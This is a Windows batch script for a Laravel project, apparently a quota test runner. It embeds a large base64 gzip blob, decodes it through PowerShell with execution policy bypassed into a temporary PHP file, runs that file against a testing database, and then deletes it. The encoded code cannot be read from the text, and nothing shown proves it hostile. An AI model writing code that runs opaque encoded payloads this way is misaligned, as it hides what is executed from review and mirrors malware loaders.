@echo off
setlocal DisableDelayedExpansion
for %%I in ("%~dp0.") do set "BACKEND=%%~fI"
if not exist "%BACKEND%\artisan" (echo GAGAL: artisan tidak ditemukan di backend.& exit /b 1)
where powershell.exe >nul 2>nul
if errorlevel 1 (echo GAGAL: PowerShell tidak tersedia.& exit /b 1)
if not exist "C:\xampp\php-8.5.5-Win32-vs17-x64\php.exe" (
  echo GAGAL: PHP 8.5.5 tidak ditemukan di C:\xampp\php-8.5.5-Win32-vs17-x64\php.exe.
  exit /b 1
)
set "PHP=C:\xampp\php-8.5.5-Win32-vs17-x64\php.exe"
set "APP_ENV=testing"
set "DB_CONNECTION=mysql"
set "DB_DATABASE=thesis_guidance_system_test"
set "DB_URL="
set "PAYLOAD=%TEMP%\sibita-kuota-%RANDOM%-%RANDOM%.b64"
set "RUNNER=%TEMP%\sibita-kuota-%RANDOM%-%RANDOM%.php"
type nul > "%PAYLOAD%"
if errorlevel 1 goto payload_failed

>>"%PAYLOAD%" echo H4sIAAAAAAAC/+09aVMbSZbf+RVpBzEl9QgJ3HbHDjT0CpDbjDEwAk/HLCYUiSqRyipVqesAE21H
>>"%PAYLOAD%" echo 7I/YX7i/ZN/LO7OqhPDVsREzMzGNqvJ495Uvq3/+ZTFdrK2FbBzTjLXyIovGxai4X7B8d6u9s7ZW
>>"%PAYLOAD%" echo 5oz0F4t3b9KQxfm7Mza/juB/yWSn+iqZ0PclTSpv3uYsEw+P4ricRwkt2LuDNCkyOi5y/CtPY/bu
>>"%PAYLOAD%" echo NcsSFhOaE/lEPFgy81VRLKxp+LNhznm5WKRZ8e4lHdOQ5e/6ZTF9cNDhfmUI33HIfi9ZXgB11q/p
>>"%PAYLOAD%" echo eMaS8IwWU7JLojxnRWudZpPby62rNvmFZEDQuX7SIU/fves9bZNtEgQ7a+sFrHJIC3pNYZddEhRT
>>"%PAYLOAD%" echo lkf5aFJGIU3GbJTf5wWbj3AYDmcfFmxcsPC8KEOWFDlMuVwj8J/g2fPnW3/b+tvm5lZAdvdI0M/n
>>"%PAYLOAD%" echo 0T1NiijoeAOeyQFRfk+nlbc/qulZRM5pEd3wMVewd17QCYcxSqI8onGU0zwSQEXFAfAZ3m3Bz3Ga
>>"%PAYLOAD%" echo JABklCbwICnjGNHMaJJT/vB0wfDFDY1zBvS7KRMxFuh2AVgOktsoS5M5YNdqb5PbNArX/uAw3qQZ
>>"%PAYLOAD%" echo o+MpaQmMOdj9s7PR4OSfAmYkEoilRIm/P9wfHZyenAwOLo5OT8So+X3+e+yNOexf9Pf75wO5zhIe
>>"%PAYLOAD%" echo uPPeDo/FFPn8CmVwfcbu8eH6LY1L1iZ/6CmLsmDJbQsHdIPdoCtH7OgB64jMJb6/AhKJ1/bb88Hw
>>"%PAYLOAD%" echo n4Nh7YBPa5/W1no//ED+M2NFmSWEZhm9/wOYVpT5dpQUHXKdhvfb/PHPqOXJpEPm0QcW7nVIRu+2
>>"%PAYLOAD%" echo xbNP5IeeYUom5Ly/iFpGtRBD/GeHiClkfc6KaRqa32UWdQQAZH1B7+OUWi+LFPQFWMvfS96iMm5v
>>"%PAYLOAD%" echo A4cnrPi1pFmYtyRZ1lkyBtkKAd33eZqMxM+WWfbv56cno4tXw9PfRvDHYDg8HZKP4unbk8H5Qf9s
>>"%PAYLOAD%" echo cAh/HR2cHg7UmhItWFMq8vb2GISrYC3D3ingu93rxemYxtMUWN/laBluSKT1g8urFf7Wf/E9Xl1c
>>"%PAYLOAD%" echo nI36BweDswshR3SxiKMxRdr3EF1L3vgEEOaLwcnF6OJfZ4PVZogt3l68Oh0e/VffqME+A2ufEcCK
>>"%PAYLOAD%" echo 86Nu1qvTcwmWIYI3Tgjk6KT/ZrDayLPToVzzPzb9IcPBP94Ozi9GbwYA7SEfVSGyM/Dt8EiMchhj
>>"%PAYLOAD%" echo kVsJj3giuQ8Ua7U39qIEdAPUuxVIaQg6WjDkyCWOQfwTxCYGOg4Z+KpbFh5VljQCly/Ao6GJlMqz
>>"%PAYLOAD%" echo sTelSRiDJLt7roMqwqiW0Ja2mbqxB7qBjo9bRjlYrVWwTACql+uYmXJwvY6JddA0KA2DSIBrGADS
>>"%PAYLOAD%" echo IUXGDRQfJQ2LZX6FdRE8cOA85y/QKbTalsnEbfhoMK9c/Vt8Z3STAoRtR1sCAEEuDrAIC7uDdk7b
>>"%PAYLOAD%" echo JwruNkOqhBH+bl2nKZinsfptW6g8B/flepTohrSeWMNtW11Ms/SOJOyODEvwonM2+DBmC76JXsyy
>>"%PAYLOAD%" echo vEV2T8yiblCwCz4zIB8/kieI902ETLcGdIMezQrwpknQXhGCgC8s1yAF+KkZAV8QhTvkPY1pMqMJ
>>"%PAYLOAD%" echo 2e9fkJCCF4/TGThqssjSezYjEBNMCKALUlTCsG6gseD/qPPCO5L7v5dRxogH+i38mWY9WhYp2uMu
>>"%PAYLOAD%" echo BJOBFE5QNJCphnnAqQKYQxc9GObN2tib0xlrOTEgqhpwGxRXzzTiq0OTBUagc8B+liY30aTMRIjC
>>"%PAYLOAD%" echo B435o9MZjJMmgNlYCj6pGEJz4S9/IWJiKwhlnNYN2Q0tY9BuMUdEFEtnmJgo7/LhXfVKLuIEgvZS
>>"%PAYLOAD%" echo bL4o7lsrLFhmMciPPRX0EMMNJ8B5YDdrCsY2EkFJQV/ZNEU7JHht6E3YDZtB4EiuUcCIpGiPQ9mz
>>"%PAYLOAD%" echo YNldEmf1BADARrBIky654CJOQ4qMZTPYBIAvCVg60DtFFCXbSgW4bGvem5j0cB+EST9oSf61m5GU
>>"%PAYLOAD%" echo I7llU1Q7oXPWqqGmoAUH8Zhm9BbCJUGHGTOASpo0KuM6hMolja3EwAEjZzH8eZqAozkfHENwSxRN
>>"%PAYLOAD%" echo AaL+ud5nlACQAQi684D88osMy2vx9beuQRBwpwYZmH8LkQSd4TxpjMbpOJ2RELUxqaBts/Mm+gBO
>>"%PAYLOAD%" echo RbPuuqSFxTat17BBdBNxO5aPpwy2V4pqRXRgZcILeh0znhYFkLdlOTj1YE6nMDG/o/gjTHOW4B8L
>>"%PAYLOAD%" echo layKHyqpFb8yEDsaj+h4DKZ+xCOkPLiSexW4xzC9y+v5YsWQkjvAm+MBD5I6ZHDy69HJgLwcnr4h
>>"%PAYLOAD%" echo UQLeeM5jt5FAq8uHnpPfXg2GAznv/ODV4E0f5dZi8smhtSo5OiGtXzrE+V+bnA4PB0Oy/y9rpBVy
>>"%PAYLOAD%" echo eSRzQiSImyZRIugosdbZl4U+Jjvql+251PRL/XZjz8DAMxfzQhBEOSERWUMWDazQvOShwognO3lL
>>"%PAYLOAD%" echo /Aijm5uWj4IcCNlR3lIwtNtNiu3tsou4AvPhN+is0lD4u5yTGBab0QXk7N1ovogxrEE56Xigqq3W
>>"%PAYLOAD%" echo kzQ5SpL08LoeeAgBIGDTIHbITaICPkU7CFR4LAPBD7wYg/aM5ws1A7bmy++DgX4CcG824mgBovA7
>>"%PAYLOAD%" echo Z/MS1IdjCWlhBOoJRholnExpVuZELF2nhYuM3cTRZFqAspdJD/Va6t/NXQZWrHV+cXj69gJqHJdb
>>"%PAYLOAD%" echo vZ+uyJnyxsoCbJOz/vk5+d///h/yh2doPu0QmczvStrvkDf35/843pGwSrDeJU8twHgVpE4VuXy1
>>"%PAYLOAD%" echo jOqjrM4D4x439t6nEdh+biTwZYkMLbtRiP/c5Wajiy9H8MSedjdlGTtCr9FNonmgZG4O4QiEwxnw
>>"%PAYLOAD%" echo OfDk0CvZtNv2cmkWsmz/Xi1nvwJn07qE5wIktR3+ATR1AeSgZxArBVdKBHOrQlRRYZtwqMTmt6PG
>>"%PAYLOAD%" echo ao1Lk42YkRt7ABDXZfOsTosl3kf4fyCVDUalUthCsGADHv2rl+hz6wC0gLBh5fA5zk7H53ririhR
>>"%PAYLOAD%" echo 2asuBf6SY2wD1A1I6+ToDWbSsCGojXSB6N3CqOL8gh1nI5BZeGpXeT7VQgrURqeL2u7sjmmFGYMi
>>"%PAYLOAD%" echo wMdYPu9xqAU2KnXOHMHo8X2MbknnDRmoNggGE5lYrIP9zNIwOgqbdFX467ZUMcihUZ5BsuVEfKO1
>>"%PAYLOAD%" echo BZVyY28Rl+OZ+kHjWKUqnHD2ftz2OZKznAho3shrsYAkAhjsnIXRMp4qTDEIgJgmW2KXRBRicFUq
>>"%PAYLOAD%" echo vU+h7gr2/U33dTrH98IICBVXg2TWrVX9mk/CneydN/bGaakTmy1Msd3XN1GW4+ttS0Fk8irWk7rB
>>"%PAYLOAD%" echo RUw8gxCH7y1kjGKUHzyCrAVb0ILksALhBCAOuuBrM7k8X/nRhOfAN1qdJxUhME4LqobotJ5xp6Wc
>>"%PAYLOAD%" echo 3DZ52T865s4K9xVSfkffR9ckL0M6VRquQgUBrgoVhJ/SW2lD1wgfGjwQOBCPua+yHqABeAfUUTm6
>>"%PAYLOAD%" echo +9Td69NKFYR9lk1xbwjfRYwjI/Fe/+xoW+ICifE9VBWE/xbFBM2BshBJQKLHzjF455GBX1SAaC/j
>>"%PAYLOAD%" echo RSGJs4np0G1i8KNMGIQ9EZrlPdKCf7Yt0xaFHTeU0hZfR11iFwg6QmRHveKZqL/eqSubJrxqBfDK
>>"%PAYLOAD%" echo pJbSRvTHLCmTyaR0lpZK6IDYB5huWR8EYcKLD3kjsDor+frQSu1tBFVovAB1iSVbBqO0cxI6ZUKi
>>"%PAYLOAD%" echo 8JFwOVa/EiDJ8MglheEz/r6qw+kAsUWkfES1X3HWbGNRSgorYODLKTza2CuTCCoSWFlqJiUcimYp
>>"%PAYLOAD%" echo 1Ir19ktpilbhuiZs1ejhgAVH2A5dr7sO/jX0vu6uzJrr7jLmyEELa1AYQRWxfF9GzkB4CmYS0mNN
>>"%PAYLOAD%" echo HljZJbFDLqnHy+nUqMxK9BZRHE3pI0VwBUUO0yTNThgTJ1Nz+qG12SHPwS5XZUzn1OBVIoD7EKdy
>>"%PAYLOAD%" echo dXIWwTwOnPQ4jXkRAf3yd8xoTtJCJDUrWxKZcDj1lbplBx+A8XlLl+xb67xqJyvxfnDK36lKypDe
>>"%PAYLOAD%" echo tYItVL2bLJ0v0wtv24MUPFpSETBOAqHLzbJtOdJvjo6jxA9is3gIG1sJjQw3IGRlnp5AxBDJQw+D
>>"%PAYLOAD%" echo JZ2fmZZe6UxdVw7ORMxiJ4E8bHN9tyhq2IFlZQERUeZQ6p2KiNIoBvQlQOU1kVEaBCZgA2ZwAKLJ
>>"%PAYLOAD%" echo rWlj56sWGFX//I0AMuLMZa8CTtVf7ZHnq4AhAmt/w5hdR1MRxz1HcpQTACwRm++III99iOxolmLl
>>"%PAYLOAD%" echo OozKa+gCWQqd69Z4mlo1hCsAnrEYi7wiAZBYCFByrFtBPIoJwbS8BgZiSd0w1WQPxv80gOy4lpVZ
>>"%PAYLOAD%" echo i+G+2U7CFlMIj3lmoIRqh5RYzUeqUyAlEnDK4Q6h7IbHZBtwUkbhzCSHkhuwIpVlN4Q/qqGy6zZM
>>"%PAYLOAD%" echo Vvez4z9WQQA4BJVHSy5V5gJVwo2wnM/vBSbXDMikcv9yVi4kRhj3QzaAFX/UChBp8rz3ogpxVdm/
>>"%PAYLOAD%" echo IPdqyqOqm/zZCZTocYKDH0yhpDopCntqJTSqkiapURfcCr2CH2l2/+0Tmc+Jry23GaMRGQE8KNbi
>>"%PAYLOAD%" echo OKVcAPYsHNECfIC1oo6ggayqA4gH0fwvbHaA59Z4q6bjEacf3kZ5mj1Eo6+XP31xEqLOnioE/JbE
>>"%PAYLOAD%" echo 2rftXXPp7bsG0suKeA+mWM1ICkcjcWzM6T5jG2h3LKDdUcgdNrJ+XgFDBkUPVjHUdngis4xjtUeU
>>"%PAYLOAD%" echo Ndzgb3AS7+kFriAKqpuiTivMBM5riScD7Fu1tHCOQABpcQRi1V8bTjy+gP11Z06BcCF9LN0KRe7J
>>"%PAYLOAD%" echo Cm5PCIg4fNoxbkwEGeAHKpEK9Ke88AOihYxNxWK7m1Ae7xLLc3DXZ2d0e25YUQH3RwR3XwKzLUIt
>>"%PAYLOAD%" echo VUUDoKylYCsnLjL+F4OMGeXNPfWunTt0U65sQX/agvIiHdAhK9s7Iq4Cj7QB6VyMPTo+Yp8IdHCz
>>"%PAYLOAD%" echo Zkye+pg4waeo+T5HegrfB5Ibl/rcXzGja+3nHztqx2rXKK2uHq0b1wxORy9Mq7Epu1Xaj7GvTb2E
>>"%PAYLOAD%" echo Fps0o9n9eXnNq7Op1LvLK3+ESQmaRlhqiy/lgUAKnU/hvi7Tr3AgUDGzkJbBKi/T7C13F1hFkQX8
>>"%PAYLOAD%" echo hqNfZ9MnqpYPPT7OG13R3zUVfTwkFg/lbAhNMV6pRjrWITFoZk191zn2luUxx6D4LrdDKgHvZ1gI
>>"%PAYLOAD%" echo fegPIQJ249uwKZkQVLAa6ZdWWzRr0EIK5rirVgxbhV06UrhazjIFknuAI/72NgVOnfmab5j1HrVN
>>"%PAYLOAD%" echo hckWq8Q2wob/WWfnDQFX9UC8QsivdULeQH1DFpf+P8IK3LdYNpYPfUA7HnHMnfjH2wIifrBXgY0r
>>"%PAYLOAD%" echo /2/y9JDj7Rx8W+lMA6J1NkGeMvOeL94qZr/ih7677uEydqKIIyyai1PhlYnyqZYLBvnlYepjovil
>>"%PAYLOAD%" echo gWmNotps37S6kQX5MdEPKTq1akEJ22cZFoC02u0YzLG9DSKKmDf6uR3pjyOCSWq+kAqy4vllJLCL
>>"%PAYLOAD%" echo SN8Hf18IHkxRvpYA9OsqQJr3onbCez2v6STCep+s8DxIBKdDAvRdhOi8eNxS0L9m9y3p6Exofbl5
>>"%PAYLOAD%" echo tbRhYnmIoDZUlkCZONX58LASSyofy8YCAP2ddevvENli4XETJeFp9pJGscLEYpKK6o2tdM9L0FLC
>>"%PAYLOAD%" echo fPaB20oeHTvGkj85Qmsp1+YPcOlmU+gUiZ6sqm5VZZN7L9UxJg4OqlV+sLFPVpb0R+xsi7ja3LtI
>>"%PAYLOAD%" echo I4MHnRHJFgaQXqKov1x2LSVW4sBXMqE08ENfC7VEQV638u5DOdgZPh/5F4Del2EZi2tEb99HZFam
>>"%PAYLOAD%" echo kKlpLIIusOvZlH1oAeRhOh9d30M61HrRbneDjaDbkmL0V7Ll0wNu9syyaAF3BvjaL2WSYvItVdpN
>>"%PAYLOAD%" echo 7iO6mBkjsMDkCnKAqkns+recKrbKimCNOniTrIs21vGqv3IEFwzLHMAagSWY2gtLTa9Z2ZqESPBJ
>>"%PAYLOAD%" echo SXpni8qVzeH6bIkXmA0SngzwSA3tV52omJyKi4rStgdlxSmuuTRs3L7zeeKm63aPZZXMp9wBkIJP
>>"%PAYLOAD%" echo JlC5AQRYAV40MTQH1U+hIZad80juYR44+WgdD8wAnwcqy6a86rHP0O7Ky5BftdVjpQ6Pmt6Aus6A
>>"%PAYLOAD%" echo ursKNcCDN3sueumkVdMGTHWUyZKEcWzRhJIzuO5oQna/xvHcrnGYJa2OZnVapVe3EihuCezW5am5
>>"%PAYLOAD%" echo TSuuI5nrtao2p242lMlrvFBMao3aT6bnnN0Zkf+MJttkSXPtl6Qf65iCVWOaaizgV0qXpTA4pDEj
>>"%PAYLOAD%" echo GeJjENZ0Cu5HBGT6fdc+D1db8qIN4imWFfaGP2wFv6Nv2eDndlCUE8zowO0Ss2O9aqpCkK2V9nZQ
>>"%PAYLOAD%" echo qeCVW/mjxkBad0ata9huf4ERI9+z491d7xnctIt6Gu6edQHGGXdZiVDq/a0mBxQMsWMY5KdTneq5
>>"%PAYLOAD%" echo VB0L1DnVSQmL87PzPE4LuY1QK9+NfrYrvXJ/ejxZ4HnuBfsgftfGOBVZVHy61I25XCafbW51BB+s
>>"%PAYLOAD%" echo nEHSCSg2oeADCN6z5oSsrNEN8LaJvTq/PHsFkidunwa8tz2Q7+1LoEHbkXHLT2tRrFuXX+e4EhUq
>>"%PAYLOAD%" echo XHpzGdLOqlDpxtTh7Mj0jU7AVwAsqHtHh/YpPRSdJcM1LTydtEPHVcNi4XZsoPzk58Hw395YJUR1
>>"%PAYLOAD%" echo sbrSZSu8sH0V5321eXXFlXyJtlczEl23mLOMXdPVaYBvIVyemGZruOHEr+zEdE7kQjrHrXCuPg1w
>>"%PAYLOAD%" echo fRE3gV70xm8mar/jgYYOhauy7VIeit1qGobdGaoUuOxwzgvlNA46QLRFzIrOdpqPeV7wxoYmM9DT
>>"%PAYLOAD%" echo ly2sSAI0Bp7aWwGhyRvJhA6R8qFNo3des1YbLMkCsssaU9u8sEIjHg55Outf0BSNJuJMTARgogWI
>>"%PAYLOAD%" echo xt/gjPmB7NZpzayYqgYgJd7nMgTEA1WeVlF1Dw5Tulp6aG1Q9PcrODqe0GnXSiGFqtvoduWlwYS9
>>"%PAYLOAD%" echo 19JgYv0uAmZgCObr5eaVuXOvWFcXatSGGX6IIcILCZUJLnqAogDg0tOnK/zwgWgbs5a5fCjbIgF8
>>"%PAYLOAD%" echo 7QT+m6iAwvCt1LFJWqR4rzbvBvbXQFyS1fn6xkRDEqji49Hx2SCgExRGUn+AyXP11aWUqzdvHu/q
>>"%PAYLOAD%" echo G12b8vfVxav+XhT+G7i15nuvJUtqIsnbd/I7AnWVi2AosbIV0IQR+FkBuCKd2+2bmrKrlpHBjYzw
>>"%PAYLOAD%" echo oh3wO29pp/IwwQM8YHtm7cy7/WB17HQK7A+bDJJwkeJpZB3kwohg+59ukrIE1CsCQ15EY3kqV83g
>>"%PAYLOAD%" echo vCTPrYkKI+O2AmL/2mPDKLlORQJWCan4hlY9eRjd0XvnrIR7k2kU88YEaXzN9X43FjQJq4hnNLay
>>"%PAYLOAD%" echo Wd6SKPygmuJMzQpDRnMRUbor8AMwmPqamw1xK00eYYCVnwbLMXUiLQ9ac4pOZ9Moc71/E4n1ncuc
>>"%PAYLOAD%" echo 5SV1qVEPgN9+54Ii0MbgnA+zBPCLwTGSKu7EyjWgrHpZVxAbcSp4YZ1FQi/0qnQVis8A1WFcCcO8
>>"%PAYLOAD%" echo W2deV4doPxiLnnpPoTp+zKdvU8OHPELZbLjijZRKv0ANOA03hWS/Xv+mEG77T4ymBJe9G1Pfvja4
>>"%PAYLOAD%" echo cklQeitT5/x8IL1uzSY/2HwWoyY4z6++DjlcpmTsPVfvL0f7KKkgLhQkh6/Kmf4cW2g7cG5iQ1Qf
>>"%PAYLOAD%" echo MdVojIy4XzMeT2fSM/iJpzpCnjF+MGF9FaeyR5228CNbErwBDoiWt5q4XQRoqk1N7qcOa5u3q6oC
>>"%PAYLOAD%" echo bPaio5yHMPMidxAu/wUUgc0N2Ws8lCE/9V4079AgzPz+Nub4jXyXWA9Fl6B/Ko/iGJv7BgIc+JAS
>>"%PAYLOAD%" echo CCl8esj+TFKZZbDoaRx+t+Zz+/ZZs538/9atXv2KVJWywk/XdPxbYVOM7ThLOo74+4rkWrt99z55
>>"%PAYLOAD%" echo m5++Rf0GnP3TWuyXcNineZXR7ggnTNZXwpay3uhs5aDqJ/HlHSuZKvl5I7mFbyhgeiq7O6x6k0lV
>>"%PAYLOAD%" echo dTy9w/MVzHf41SURWJusxVSb/P35t8E+EvyMyEcsZJky40ci4+E+N5QfiYxJz5QuWovqhMekQ5jr
>>"%PAYLOAD%" echo ZO4Hary99aeZYG3guhuG4txLUXb0jwDEG6g5ei+cOLUSB9Qt4oS6tSMq9kdkmsCFwD7s7Tr1vLq6
>>"%PAYLOAD%" echo ou1zVH87RPK+jxKd7I21q23T/m670e7THe2fRXVYuedt+HBTxbV/6v3oHG7aJga7yvehq3xJL7b8
>>"%PAYLOAD%" echo FPRD3yiF8gfsqI4h/307yrmk4hLn37ejViJWzcWh79r28NVuQrkIfdPrXt/9lpeW7H9fiHqAUvq4
>>"%PAYLOAD%" echo AP3lEG4GRbzg1XC/RdzJ1XD88vh6Ru26dZ2O27aJr+teqoPWvWuzIrS1rdEeuM7CjwCXC2AdpFoy
>>"%PAYLOAD%" echo VwSyXlCbAVbrL4V1rak3oc5nLk095DUw810ngLgA282/Kg3xxYRliwxFMavUdukdjZuz2+U+apUo
>>"%PAYLOAD%" echo +TNAM59YWAm2ikuwwfJe2hDx7hXMyUJ6A44SN1BdjSIHx+3tA8MVoLDteBUM83YZHIY36v7iowAx
>>"%PAYLOAD%" echo Rnd3t3I1ddm+4oOifC9avZHZuPGTeismWqSXGA5vgK2qnbo+3jkvD/GoNqe6BGRuQDZlV9ifyr/T
>>"%PAYLOAD%" echo gJGwzp/sDml9jXKHI94Rt0gxmevwWlDlG9Az0SkDQKAwR/w+ZkyXZFivB+dHb87eHvdPbBBUB6N/
>>"%PAYLOAD%" echo 0vJX0VC18M4okV+8LISaI77Ip1K/Dk/9/JSvg9WsHfvblogXnrgWCDZPMS2g7X8pzCZ8s5/AoS0m
>>"%PAYLOAD%" echo dBf4RQU0hDhCfkuhbX85308PsOxlfb3bubTkWFcz75jBV7fh+oZ3Add8or/2eomfqJiWvmUJi/pP
>>"%PAYLOAD%" echo 87/ApOmLFxf+rVZXeDh5jcCq70ZYBq/rfbWihsRquYFP6iaghqfHx/v9g9fk1/6v/eNtFJtoltOq
>>"%PAYLOAD%" echo 1KqTO4BP/xsHSjzT69Z9S8NPYcVmtiDzz33wLnpEb4FZJl7//SS/FaxlhacUb8Qpbav9qV7gtvi/
>>"%PAYLOAD%" echo JAIftPTj9s7/AYE+1nrpagAA

echo Menyiapkan runner sementara dan mengunci konfigurasi ke database testing...
powershell.exe -NoLogo -NoProfile -ExecutionPolicy Bypass -Command "$ErrorActionPreference=[System.Management.Automation.ActionPreference]::Stop;$b=[Convert]::FromBase64String([IO.File]::ReadAllText($env:PAYLOAD));$i=[IO.MemoryStream]::new($b);$g=[IO.Compression.GZipStream]::new($i,[IO.Compression.CompressionMode]::Decompress);$o=[IO.File]::Create($env:RUNNER);$g.CopyTo($o);$o.Dispose();$g.Dispose();$i.Dispose()"
if errorlevel 1 goto decode_failed
if not exist "%RUNNER%" goto decode_failed
"%PHP%" "%RUNNER%" "%BACKEND%"
set "RESULT=%ERRORLEVEL%"
goto cleanup
:payload_failed
echo GAGAL: tidak dapat membuat payload sementara.
set "RESULT=1"
goto cleanup
:decode_failed
echo GAGAL: tidak dapat membangun runner sementara.
set "RESULT=1"
:cleanup
if exist "%RUNNER%" del /q "%RUNNER%" >nul 2>nul
if exist "%PAYLOAD%" del /q "%PAYLOAD%" >nul 2>nul
exit /b %RESULT%
